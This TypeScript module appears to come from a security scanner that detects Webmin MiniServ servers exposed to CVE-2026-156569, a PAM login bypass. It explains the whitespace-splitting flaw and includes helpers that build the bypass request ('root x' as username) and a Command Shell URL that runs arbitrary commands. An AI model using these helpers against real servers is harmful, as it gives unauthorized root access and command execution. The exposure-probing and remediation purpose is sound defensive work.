/**
 * Webmin MiniServ (CVE-2026-156569) — exposure fingerprint + bypass helpers.
 *
 * Webmin through 2.680 lets the miniserv worker start a PAM conversation with
 * an attacker-supplied username that contains whitespace. The privileged main
 * process replies `2 <user> <ok> <expired> <nonexist>`; the worker splits that
 * line on whitespace, so a failed PAM login for `root x` (`2 root x 0 0 0`)
 * is read as user=`root`, ok=`x` (truthy) and creates a root session. Needs
 * full PAM conversations (`pam_conv=1`) AND PAM-only logins (`pamany=<user>`)
 * in /etc/webmin/miniserv.conf. An unauthenticated GET to `/` redirects to
 * `/pam_login.cgi?initial=1&question=Username` when PAM conversation login is
 * enabled (otherwise it redirects to `/session_login.cgi`), so the scanner
 * can see the `pam_conv` half of the precondition without sending a payload.
 *
 * Raw node:http/https is used because Webmin's default port 10000 is HTTPS
 * with a self-signed certificate that fetch/undici would reject.
 */

import http from "node:http";
import https from "node:https";
import net from "node:net";
import type { FindingInput } from "../types";

const UA = "PARASIITE-Scanner/1.0 (+authorized scan)";
const TIMEOUT_MS = 10_000;
const MAX_BODY = 48_000;

export const WEBMIN_PORT = 10000;
export const WEBMIN_PAM_LOGIN_PATH = "/pam_login.cgi";
export const WEBMIN_SHELL_PATH = "/shell/index.cgi";
/** Last packaged release affected by CVE-2026-156569. */
export const WEBMIN_AFFECTED_MAX = "2.680";

export type WebminHttpResult = {
  status: number;
  headers: http.IncomingHttpHeaders;
  body: string;
  location: string | null;
  setCookie: string[];
};

export type WebminRequestOptions = {
  method?: "GET" | "POST";
  headers?: Record<string, string>;
  body?: string;
  timeoutMs?: number;
  maxBody?: number;
};

export async function webminRequest(url: string, opts: WebminRequestOptions = {}): Promise<WebminHttpResult | null> {
  let safe: URL;
  try {
    safe = new URL(url);
  } catch {
    return null;
  }
  if (safe.protocol !== "http:" && safe.protocol !== "https:") return null;
  const timeoutMs = opts.timeoutMs ?? TIMEOUT_MS;
  const maxBody = opts.maxBody ?? MAX_BODY;
  const body = opts.body;
  const headers: Record<string, string> = {
    Accept: "text/html,application/xhtml+xml,*/*;q=0.5",
    "User-Agent": UA,
    Connection: "close",
    ...(opts.headers ?? {}),
  };
  if (body !== undefined) headers["Content-Length"] = String(Buffer.byteLength(body));

  const lib = safe.protocol === "https:" ? https : http;
  return await new Promise<WebminHttpResult | null>((resolve) => {
    let settled = false;
    const finish = (value: WebminHttpResult | null) => {
      if (settled) return;
      settled = true;
      resolve(value);
    };
    const req = lib.request(
      {
        protocol: safe.protocol,
        hostname: safe.hostname,
        port: safe.port ? Number(safe.port) : safe.protocol === "https:" ? 443 : 80,
        path: `${safe.pathname}${safe.search}`,
        method: opts.method ?? "GET",
        headers,
        timeout: timeoutMs,
        rejectUnauthorized: false,
        servername: net.isIP(safe.hostname) ? undefined : safe.hostname,
      } as https.RequestOptions,
      (res) => {
        const chunks: Buffer[] = [];
        let size = 0;
        res.on("data", (chunk: Buffer) => {
          if (size < maxBody) {
            chunks.push(chunk);
            size += chunk.length;
          }
        });
        res.on("end", () => {
          const rawCookies = res.headers["set-cookie"];
          finish({
            status: res.statusCode ?? 0,
            headers: res.headers,
            body: Buffer.concat(chunks).toString("utf8").slice(0, maxBody),
            location: typeof res.headers.location === "string" ? res.headers.location : null,
            setCookie: Array.isArray(rawCookies) ? rawCookies : rawCookies ? [rawCookies] : [],
          });
        });
        res.on("error", () => finish(null));
      }
    );
    req.on("timeout", () => {
      req.destroy();
      finish(null);
    });
    req.on("error", () => finish(null));
    if (body !== undefined) req.write(body);
    req.end();
  });
}

/** Parse `Server: MiniServ/2.680` (or MiniServ/1.xxx). */
export function parseWebminServerHeader(serverHeader: string | string[] | undefined): string | null {
  const value = Array.isArray(serverHeader) ? serverHeader[0] : serverHeader;
  const m = /MiniServ\/([0-9][0-9A-Za-z._-]*)/i.exec(value ?? "");
  return m ? m[1]! : null;
}

/** True when the Webmin version is <= max (unknown versions are treated as affected). */
export function webminVersionAtMost(version: string | null, max: string = WEBMIN_AFFECTED_MAX): boolean {
  if (!version) return true;
  const a = version.split(".").map((n) => parseInt(n, 10) || 0);
  const b = max.split(".").map((n) => parseInt(n, 10) || 0);
  for (let i = 0; i < Math.max(a.length, b.length); i++) {
    const x = a[i] ?? 0;
    const y = b[i] ?? 0;
    if (x !== y) return x < y;
  }
  return true;
}

/** A 32-hex session id cookie (Webmin's generate_random_id is 16 random bytes hex-encoded). */
export function parseWebminSessionCookie(setCookie: string[]): { name: string; value: string } | null {
  for (const raw of setCookie) {
    const m = /^([A-Za-z0-9_]+)=([a-f0-9]{32})(?:;|$)/i.exec(raw.trim());
    if (m && m[1]!.toLowerCase() !== "testing") return { name: m[1]!, value: m[2]!.toLowerCase() };
  }
  return null;
}

/**
 * Unauthenticated PAM start request. The answer is the username; `root x` is
 * passed to PAM as one username, fails, and the whitespace-split reply logs
 * the Webmin user `root` in. `testing=1` satisfies handle_login's test cookie;
 * `notestingcookie=1` is the form's equivalent fallback.
 */
export function webminBypassPath(user = "root"): string {
  const answer = `${user} x`;
  return `${WEBMIN_PAM_LOGIN_PATH}?answer=${encodeURIComponent(answer)}&notestingcookie=1`;
}

/** Command Shell module URL: authenticates, runs the command via Perl pipe and prints output in <pre>. */
export function webminShellPath(command: string): string {
  return `${WEBMIN_SHELL_PATH}?cmd=${encodeURIComponent(command)}`;
}

export type WebminProbeResult = {
  baseUrl: string;
  version: string | null;
  pamConversation: boolean;
  evidenceLines: string[];
  findings: FindingInput[];
};

/**
 * Read-only exposure probe. Tries HTTPS then HTTP on the Webmin port and
 * inspects the unauthenticated redirect from `/` (no payload is sent; the
 * bypass itself is the armed connector's job).
 */
export async function probeWebmin(hostname: string, port = WEBMIN_PORT): Promise<WebminProbeResult | null> {
  for (const scheme of ["https", "http"] as const) {
    const baseUrl = `${scheme}://${hostname}:${port}`;
    const res = await webminRequest(`${baseUrl}/`);
    if (!res || res.status === 0) continue;

    const version = parseWebminServerHeader(res.headers.server);
    const location = res.location ?? "";
    const body = res.body;
    const redirectsToPam = /pam_login\.cgi/i.test(location);
    const redirectsToSession = /session_login\.cgi/i.test(location);
    const bodyMentionsPam = /pam_login\.cgi/i.test(body);
    const bodyMentionsSession = /session_login\.cgi/i.test(body);
    const looksWebmin =
      version !== null || redirectsToPam || redirectsToSession || bodyMentionsPam || bodyMentionsSession || /MiniServ|Webmin/i.test(body);
    if (!looksWebmin) continue;

    const pamConversation = redirectsToPam || (!redirectsToSession && bodyMentionsPam);
    const label = `Webmin MiniServ${version ? ` ${version}` : ""} on ${baseUrl}`;

    if (!pamConversation) {
      return {
        baseUrl,
        version,
        pamConversation: false,
        evidenceLines: [
          `${label}: unauthenticated request redirects to session login${redirectsToSession ? ` (${location})` : ""}; full PAM conversations (pam_conv=1) are not indicated — CVE-2026-156569 needs pam_conv=1 and pamany=<user>.`,
        ],
        findings: [],
      };
    }

    if (!webminVersionAtMost(version)) {
      return {
        baseUrl,
        version,
        pamConversation: true,
        evidenceLines: [
          `${label}: PAM conversation login is enabled (${location || "pam_login.cgi"}), but the server version is above ${WEBMIN_AFFECTED_MAX} — not affected by CVE-2026-156569.`,
        ],
        findings: [],
      };
    }

    return {
      baseUrl,
      version,
      pamConversation: true,
      evidenceLines: [
        `${label}: PAM conversation login is enabled (unauthenticated redirect → ${location || "pam_login.cgi"}); version ${version ?? "unknown"} is within the CVE-2026-156569 range (through ${WEBMIN_AFFECTED_MAX}); PAM-only user mapping (pamany=<user>) is required for the bypass and is confirmed by the armed connector.`,
      ],
      findings: [
        {
          title: `Webmin MiniServ${version ? ` ${version}` : ""} (<= ${WEBMIN_AFFECTED_MAX}) exposed with PAM conversation login — CVE-2026-156569 auth-bypass candidate`,
          severity: "HIGH",
          category: "Exposed Service / Webmin",
          description:
            "Webmin's miniserv redirects unauthenticated requests to its full-PAM conversation login page (pam_login.cgi), which means pam_conv=1 is enabled. " +
            "In Webmin through 2.680, a PAM conversation started with a username containing whitespace (e.g. `root x`) produces a reply line whose fields shift when split, so a failed PAM login is accepted as a successful login for the first word (root). " +
            "The bypass additionally requires a PAM-only user mapping (pamany=<user>) in /etc/webmin/miniserv.conf, which cannot be read unauthenticated; the WEBMIN_PAM_RCE connector confirms it and proves a root session + command execution.",
          evidence:
            `GET ${baseUrl}/ → HTTP ${res.status}${location ? ` Location: ${location}` : ""}\n` +
            `Server: ${String(res.headers.server ?? "(none)")}\n` +
            `PAM conversation login enabled (pam_conv=1); version ${version ?? "unknown"} <= ${WEBMIN_AFFECTED_MAX}.`,
          remediation:
            "Upgrade Webmin to a release with the miniserv PAM whitespace fixes (post-2.680 / 2.690+ once packaged), or set pam_conv=0 or remove the pamany= mapping in /etc/webmin/miniserv.conf and restart Webmin. Restrict port 10000 to trusted networks.",
          references: [
            "https://www.cve.org/CVERecord?id=CVE-2026-156569",
            "https://www.vulncheck.com/advisories/webmin-through-2.680-authentication-bypass-via-pam-conversation-login-field-injection",
            "https://blog.ostorlab.co/webmin-pam-login-bypass-cve-2026-156569.html",
          ],
        },
      ],
    };
  }
  return null;
}
